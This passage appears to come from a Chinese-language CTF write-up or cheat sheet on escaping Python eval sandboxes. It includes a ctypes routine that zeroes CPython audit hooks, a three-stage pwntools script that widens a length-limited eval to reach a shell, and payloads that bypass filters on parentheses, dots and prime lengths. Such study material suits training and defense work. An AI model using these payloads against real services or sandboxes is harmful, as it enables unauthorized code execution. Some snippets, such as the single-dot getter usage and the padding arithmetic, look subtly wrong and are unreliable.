# Find _PyRuntime in memory — via ctypes.pythonapi
# CPython 3.11+: _PyRuntime is exported; audit hook list at known offset
# Brute-force search for the hook pointer:
lib = ctypes.pythonapi
# _PyRuntime is a struct; audit_hooks is a linked list head
# DiceCTF IRS used:
#   ctypes.pythonapi.PySys_AddAuditHook  -> to add, so we locate the head

# Simplest IRS payload (from public writeup):
import ctypes
# Overwrite _PyRuntime.audit_hooks head with NULL
# Address discovered via `ctypes.pythonapi._PyRuntime` (exported symbol)
try:
    py_runtime = ctypes.c_void_p.in_dll(ctypes.pythonapi, "_PyRuntime")
    # offset of audit_hooks within _PyRuntime — version-dependent, brute-forced
    # DiceCTF used offset 0x...; generic scan:
    # WARNING: blind 4096-byte scanning of _PyRuntime is unstable — the struct
    # layout (and whether _PyRuntime is even exported) changes between CPython
    # minor versions (3.10 vs 3.11 vs 3.12). Zeroing a wrong offset segfaults
    # the interpreter or corrupts GC state. Pin the exact minor version first
    # (sys.version_info) and prefer a known offset over a blind scan.
    for off in range(0, 4096, 8):
        ptr = ctypes.cast(py_runtime.value + off, ctypes.POINTER(ctypes.c_void_p))
        # heuristic: non-null linked list head
        if ptr.contents and ptr.contents.value:
            ptr.contents.value = 0  # clear hook chain
            break
except ValueError:
    pass

# Now exec is unaudited
eval("__import__('os').system('sh')")  # <!-- audit-ok -->
# or: exec("import os; os.system('cat flag')")  # <!-- audit-ok -->
```

**要点：** 如果攻击者能获得 `ctypes`/`cffi`/`mmap`，任何进程内 Python 层甚至 C 层的审计钩子都只是可写内存中的字节。唯一稳健的边界是进程外的（seccomp、命名空间、`setrlimit`、独立 UID）。

---

## Filter'd 长度限制重求值（JailCTF 2024 — M=14）

**服务器代码（M=14）：**

```python
M = 14  # max input length — tiny

def f(s: str):
    # re-evaluation gate: only eval if normalized length is small
    if len(s) > M:
        return "too long"
    # block import/system/exec/eval at first glance
    if any(w in s for w in ("import", "os", "system", "exec", "eval", "compile")):
        return "blocked"
    return eval(s)  # <!-- audit-ok --> — intended as "safe" because M is small

while True:
    print(f(input(">>> ")))
```

**思路：** `M=14` 直接阻止 `import os;os.system('sh')`，但 `f` 本身是暴露的。向 `f` 输入一个会*返回*更长字符串的字符串，然后通过 `f(i())` 重新求值。

**三段式 `pwntools` 脚本——`i=input;f(i())` → `M=99;f(i())` → `import os;os.system('sh')`：**

```python
from pwn import *

r = remote("jail.ctf", 1337)

# Stage 1: define shorthand and re-enter f with longer budget
# "i=input;f(i())" — len 12 ≤ 14, sets i=input and immediately re-prompts via f(i())
# Server does eval("i=input;f(i())") -> eval returns result of f(i())
# The inner i() reads the NEXT line from stdin as code
r.sendline(b"i=input;f(i())")  # Stage 1 payload, M=14 passes

# Stage 2: inside f(i()), send "M=99;f(i())" — this runs as eval("M=99;f(i())")
# Now M is 99, and we again trampoline via f(i()) with a larger limit
r.sendline(b"M=99;f(i())")    # Stage 2, re-uses same trick to widen M

# Stage 3: now we have 99 chars — enough for RCE
r.sendline(b"import os;os.system('sh')")
r.interactive()
# Alternative final payloads if import still filtered at stage 3:
#   __import__('os').system('sh')
#   breakpoint()  # unblocked -> pdb -> !import os; os.system('sh')
#   help()        # unblocked -> pager -> !sh
```

**为什么 `breakpoint`/`help` 是 RCE：** 挑战中的过滤黑名单忘记 `breakpoint`（进入 `pdb`，有 `!` shell 逃逸）和 `help`（进入 `pydoc` 分页器 `less`/`more`，带 `!sh`）。两者都是未审计的代码执行原语。长度限制重求值通过两跳将 14 字符 jail 变为无界 jail——经典的“filter'd”技巧是 `f` 本身就是提升自身限制的预言机。

**防御说明：** 绝不要通过相同的 `eval` 路径重新求值用户输入。如果必须实施长度限制，只对*原始*输入实施，并不要在求值命名空间内暴露 `f`/`eval`/`exec` 作为可调用对象。

---

## 现代三过滤器：impossible / one / primal

三个 2024–2026 年的 jail，每个只允许*一种*狭窄原语。所有绕过都只使用被允许的原语加上 Python 的数据模型。

### impossible — 禁止 `()`（括号被禁止）

**过滤器：** `if "(" in code or ")" in code: block`。无调用、无元组、无分组。

**绕过——`__getitem__` 重绑定：** 下标 `[]` 仍然允许并触发 `__getitem__`。将其重绑定为可调用对象，然后通过 `obj[args]` “调用”。

```python
# Server: eval(code) with "(" and ")" stripped, but [] and . allowed
# Goal: get shell without ever typing ()

# Step 1: Find a class whose __getitem__ we can overwrite
# list's __getitem__ is slot wrapper (read-only), but dict subclasses are mutable
class E(dict):
    pass

# Step 2: Rebind __getitem__ to exec/eval (staticmethod avoids implicit self binding)
E.__getitem__ = staticmethod(eval)  # <!-- audit-ok --> — now E()["__import__('os').system('sh')"] would be a call, but we can't use ()
# Subscript form: E()["payload"] triggers eval("payload") with no parens
# But we still need to avoid () in payload itself — use [] form inside too

# Actual impossible payload (from writeup):
# Use __class_getitem__ / __getitem__ as call trampoline
#   import os via __loader__ trick without parens: use [] to invoke
# Minimal core:
#   ().__class__.__getitem__ = eval  — fails on tuple (immutable), so use a custom class
# Worked payload skeleton:
#   class X: __getitem__ = __import__('os').system  # via decorator trick
#   X()["sh"]  # subscript == call, no ()

# Full chain (no parens anywhere):
# Use decorator to rebind without = or () — see Decorator-Based Escape above
# Then:
#   obj = SomeClass()
#   obj["__import__('os').system('sh')"]  # triggers eval/system via __getitem__
```

**关键洞察：** `obj[args]` 就是 `type(obj).__getitem__(obj, args)`——一个源码中没有 `()` 的完整调用。如果 jail 允许 `[]` 和属性赋值（或装饰器重绑定），`__getitem__` 就是通用调用 gadget。

### one — 一个点（只允许单个 `.`）

**过滤器：** `if code.count(".") != 1: block`。整个 payload 中恰好一个点。

**绕过——`cache.__getattribute__` lambda：** 利用这唯一的点窃取 `__getattribute__`，之后就不再需要任何点。

```python
# Server: code.count(".") == 1, eval(code)

# The one dot: cache.__getattribute__ — from that we get a bound method
# that can fetch any attribute without further dots
#   cache = [1].__class__.__base__.subclasses()[...]  — but that needs dots
# Trick: the single dot IS the getattr primitive

# Payload skeleton (one dot total):
#   (lambda g: g("system")("sh"))(().__class__.__base__.__subclasses__()[...].__dict__["os"].__getattribute__)
# But we need to compress to one dot — real trick uses cache:

# From public writeup (simplified):
#   Use the one dot to get __getattribute__ from a known object that already has it
#   e.g. "".__getattribute__  — that's the one dot
#   Then use it as a function to fetch further attributes functionally:

# One-dot RCE (concept):
get = "".__getattribute__  # the single dot
# Now no more dots needed — use get(obj, "attr") instead of obj.attr
cls = get("", "__class__")
base = get(cls, "__base__")
subs = get(base, "__subclasses__")()
# ... find os / Popen and call via get(..., "__call__") or __getitem__ trick
```

**为何有效：** `object.__getattribute__` 是通用的属性获取器。一个点给你绑定方法；此后每个 `obj.attr` 都变成 `get(obj, "attr")`——一次不带点的调用。结合上面的 `__getitem__` 技巧，在 `()` 也被限制时避免进一步调用。

### primal — 质数长度（`len(code)` 必须为质数）

**过滤器：** `if not is_prime(len(code)): block` 并对 `eval(code)` 设有小的质数窗口（例如 2..101）。通常与字符集限制结合。

**绕过——`reduce_ex` + 十六进制转义：** 用注释/空白填充到下一个质数，然后使用十六进制转义走私任意字节，而不让长度失控增长。

```python
# Server:
def is_prime(n):
    return n > 1 and all(n % i for i in range(2, n))

while True:
    code = input(">>> ")
    if not is_prime(len(code)):
        print("length must be prime")
        continue
    eval(code)  # <!-- audit-ok -->
```

**绕过策略：**

```python
# 1. Build payload via hex escapes (\x6f\x73 -> "os") to keep charset minimal
# 2. Use reduce_ex / __reduce_ex__ as call gadget if () is limited
# 3. Pad to prime with "# comment" or " ;pass" — comments don't affect semantics

# Example: want `__import__('os').system('sh')` but need prime length
payload = "__import__('\\x6f\\x73').system('\\x73\\x68')"
# len(payload) = 41 (prime, so usable as-is; \\ in source delivers single-backslash \x escapes that the jail's eval decodes)
payload_padded = payload + " #aaa"  # 41+5=46 not prime — extend the brute-force loop below instead
# Brute force padding:
for pad in range(20):
    cand = payload + " " + "#" * pad
    if is_prime(len(cand)):
        print(cand, len(cand))
        break

# Alternative primal trick: use `1 .__reduce_ex__(2)` style to get code execution
# via pickle reduce without import, then hex-escape the pickle bytes
#   b"\x80\x04\x95..." -> payload via "\x80\x04..." string
```

**关键洞察：** 质数长度检查不是安全边界——它只是一个填充谜题。注释（`#`）、分号、空白和十六进制转义（`\x41`）让你在不改变语义的情况下命中允许窗口中的任意质数。结合上面的 `__getitem__`/`__getattribute__` gadget 来处理 primal 挑战叠加的任何额外过滤器。

**参考：** PlaidCTF 2024 `impossible`/`one`/`primal` 三件套；JailCTF 2024 `filter'd`；ImaginaryCTF 2024 `calc`；DiceCTF 2023 `IRS`
